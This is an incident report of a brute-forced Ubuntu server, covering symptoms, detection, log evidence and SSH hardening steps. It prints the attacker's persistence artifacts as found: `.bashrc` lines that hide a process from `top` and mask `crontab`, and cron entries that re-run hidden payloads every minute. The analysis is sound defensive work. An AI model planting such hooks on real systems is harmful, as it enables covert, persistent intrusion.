# Symptoms

The ssh non-interactive commands not working anymore. 
For example:
`ssh ubuntu@IP 'ls -al'`
returned empty string all the time. 
One effect of this was that all ansible playbooks executions failed.   
If I tried to ssh first on the machine and then running the command everything was fine. 

# Detection
In `.bashrc` we had only this 3 line (the old content was removed).
```
[[ $- != i ]] && [[ -z "$SSH_TTY" ]] && ! [[ "$SSH_ORIGINAL_COMMAND" =~ (^|/)scp|rsync ]] && ! [[ "$SSH_SUBSYSTEM" =~ sftp ]] && exit 0
top() { trap 'tput cnorm' INT; tput civis; { script -q -c "/usr/bin/top" /dev/null | sed -e '/>_/d' -e '/3469870/d'; } || /usr/bin/top; tput cnorm; }
crontab() { --- 2>&1 | sed 's/---/crontab/' 2>/dev/null; }
```
Removing this lines or the entire `.bashrc` recreated the file immediately.

After changing the root password and commenting the .bashrc content I found:
`sudo crontab -l`

```
@reboot /bin/sh -c "(cd '/var/tmp' && [ -f 'apt.log' ] && (chattr -i 'apt.log' 2>/dev/null; chmod +x 'apt.log' && ./'apt.log')); (cd '$HOME' && [ -f '.bash_logout' ] && (chattr -i '.bash_logout' 2>/dev/null; chmod +x '.bash_logout' && ./'.bash_logout')); "
* * * * * /bin/sh -c "(cd '/var/tmp' && [ -f 'apt.log' ] && (chattr -i 'apt.log' 2>/dev/null; chmod +x 'apt.log' && ./'apt.log')); (cd '$HOME' && [ -f '.bash_logout' ] && (chattr -i '.bash_logout' 2>/dev/null; chmod +x '.bash_logout' && ./'.bash_logout')); "
```

When I've tried to do a `ps` on the process that was hiddent in the `.bashrc` I've found:
```
root     3906174       1  0 10:11 ?        00:00:05 /tmp/sshd
```
This is a backdoor sshd that has the scope of avoiding any SSH Hardening or extra safety configs.   

# Root Cause
Since the machine was not protected with SSH Hardening, a brute-force was performed. 
The auth logs confirmed this:
`sudo ausearch -p 3906174 -i 2>/dev/null | tail -n 50`

```
Dec 13 10:23:19 agent-one-1 sshd[3925062]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=167.99.43.23  user=root
Dec 13 10:23:20 agent-one-1 sshd[3925059]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:23:22 agent-one-1 sshd[3925062]: Failed password for root from 167.99.43.23 port 55030 ssh2
Dec 13 10:23:22 agent-one-1 sshd[3925059]: Failed password for root from 209.38.41.181 port 37110 ssh2
Dec 13 10:23:24 agent-one-1 sshd[3925059]: Connection closed by authenticating user root 209.38.41.181 port 37110 [preauth]
Dec 13 10:23:51 agent-one-1 sshd[3925728]: Invalid user admin from 165.232.93.108 port 49412
Dec 13 10:23:52 agent-one-1 sshd[3925728]: pam_unix(sshd:auth): check pass; user unknown
Dec 13 10:23:52 agent-one-1 sshd[3925728]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=165.232.93.108
Dec 13 10:23:54 agent-one-1 sshd[3925728]: Failed password for invalid user admin from 165.232.93.108 port 49412 ssh2
Dec 13 10:23:56 agent-one-1 sshd[3925728]: Connection closed by invalid user admin 165.232.93.108 port 49412 [preauth]
Dec 13 10:24:06 agent-one-1 sshd[3926030]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:24:08 agent-one-1 sshd[3926030]: Failed password for root from 209.38.41.181 port 55478 ssh2
Dec 13 10:24:46 agent-one-1 sshd[3926831]: Invalid user admin from 165.232.93.108 port 56264
Dec 13 10:24:46 agent-one-1 sshd[3926831]: pam_unix(sshd:auth): check pass; user unknown
Dec 13 10:24:46 agent-one-1 sshd[3926831]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=165.232.93.108
Dec 13 10:24:48 agent-one-1 sshd[3926831]: Failed password for invalid user admin from 165.232.93.108 port 56264 ssh2
Dec 13 10:25:38 agent-one-1 sshd[3928354]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:25:40 agent-one-1 sshd[3928354]: Failed password for root from 209.38.41.181 port 50298 ssh2
```
The IPs listed here are from all over the world (Vietnam, Netherland, etc).

`sudo journalctl _COMM=sshd | grep "Accepted" | grep ansible | grep "Accepted password for ansible`

```
Dec 09 06:49:44 agent-one-1 sshd[53527]: Accepted password for ansible from 68.183.10.5 port 56818 ssh2
Dec 09 14:54:54 agent-one-1 sshd[428495]: Accepted password for ansible from 152.42.132.45 port 39344 ssh2
Dec 10 12:25:18 agent-one-1 sshd[1546786]: Accepted password for ansible from 142.93.229.24 port 59058 ssh2
Dec 10 22:18:04 agent-one-1 sshd[3900]: Accepted password for ansible from 152.42.140.179 port 38738 ssh2
Dec 10 22:19:57 agent-one-1 sshd[4033]: Accepted password for ansible from 152.42.140.179 port 33922 ssh2
Dec 11 11:11:40 agent-one-1 sshd[14221]: Accepted password for ansible from 152.42.134.118 port 36990 ssh2
Dec 11 11:15:43 agent-one-1 sshd[14387]: Accepted password for ansible from 152.42.134.118 port 58076 ssh2
Dec 11 20:34:36 agent-one-1 sshd[526364]: Accepted password for ansible from 209.38.103.93 port 46276 ssh2
Dec 12 17:36:08 agent-one-1 sshd[2577119]: Accepted password for ansible from 64.225.66.224 port 35936 ssh2
Dec 17 11:19:42 agent-one-1 sshd[2168]: Accepted password for ansible from 79.119.88.42 port 58214 ssh2
Dec 17 11:23:10 agent-one-1 sshd[1777]: Accepted password for ansible from 79.119.88.42 port 57976 ssh2
Dec 17 11:23:37 agent-one-1 sshd[1900]: Accepted password for ansible from 79.119.88.42 port 57977 ssh2
```

`sudo journalctl _COMM=sshd | grep -E "Failed|authentication failure" | wc -l`
```
15515
```

`sudo journalctl _COMM=sshd | grep -E "Failed|authentication failure" | grep from| awk -F'from' '{print $2}' | awk '{print $1}' | sort | uniq | wc -l`
```
212
```

`sudo journalctl _COMM=sshd | grep -E "Failed|authentication failure" | tail`
```
Dec 17 11:43:25 agent-one-1 sshd[2201]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=103.203.210.119
Dec 17 11:43:27 agent-one-1 sshd[2201]: Failed password for invalid user support from 103.203.210.119 port 49132 ssh2
Dec 17 11:44:32 agent-one-1 sshd[2213]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=123.129.245.249  user=root
Dec 17 11:44:34 agent-one-1 sshd[2213]: Failed password for root from 123.129.245.249 port 43776 ssh2
Dec 17 11:44:37 agent-one-1 sshd[2217]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=50.217.255.171  user=root
Dec 17 11:44:39 agent-one-1 sshd[2217]: Failed password for root from 50.217.255.171 port 43005 ssh2
Dec 17 11:45:43 agent-one-1 sshd[2229]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=31.173.66.222
Dec 17 11:45:45 agent-one-1 sshd[2229]: Failed password for invalid user blank from 31.173.66.222 port 47182 ssh2
Dec 17 11:50:16 agent-one-1 sshd[2338]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=220.246.43.172
Dec 17 11:50:18 agent-one-1 sshd[2338]: Failed password for invalid user Root from 220.246.43.172 port 51203 ssh2
```

`sudo journalctl -f _COMM=sshd`
```
Dec 17 11:50:49 agent-one-1 sshd[2344]: Accepted password for ansible from 79.119.88.42 port 62629 ssh2
Dec 17 11:50:49 agent-one-1 sshd[2344]: pam_unix(sshd:session): session opened for user ansible(uid=1001) by ansible(uid=0)
Dec 17 11:57:03 agent-one-1 sshd[2736]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.134.26.236  user=root
Dec 17 11:57:04 agent-one-1 sshd[2736]: Failed password for root from 45.134.26.236 port 40461 ssh2
Dec 17 11:57:05 agent-one-1 sshd[2736]: Connection closed by authenticating user root 45.134.26.236 port 40461 [preauth]
Dec 17 11:57:05 agent-one-1 sshd[2739]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.134.26.236  user=root
Dec 17 11:57:07 agent-one-1 sshd[2739]: Failed password for root from 45.134.26.236 port 38081 ssh2
Dec 17 11:57:07 agent-one-1 sshd[2739]: Connection closed by authenticating user root 45.134.26.236 port 38081 [preauth]
Dec 17 11:57:08 agent-one-1 sshd[2744]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.134.26.236  user=root
Dec 17 11:57:09 agent-one-1 sshd[2744]: Failed password for root from 45.134.26.236 port 32647 ssh2
```

# Quick Action

1. Stop the machine
2. Invalidate all the secrets that were compromised (including ssh key). Most important the Google Cloud API Key was on the machine and could have been used to produced huge costs (see [Student hit with a $55,444.78 Google Cloud bill after Gemini API key leaked on GitHub](https://www.reddit.com/r/googlecloud/comments/1noctxi/student_hit_with_a_5544478_google_cloud_bill/) )

# Mitigation 

## SSH Hardening

In `/etc/ssh/sshd_config` set:

```
Port 9456 #Set here any port you want but be sure to update also the inventory.ini file
PermitRootLogin no
PasswordAuthentication no
```
And reboot the machine (or restart the sshd service).

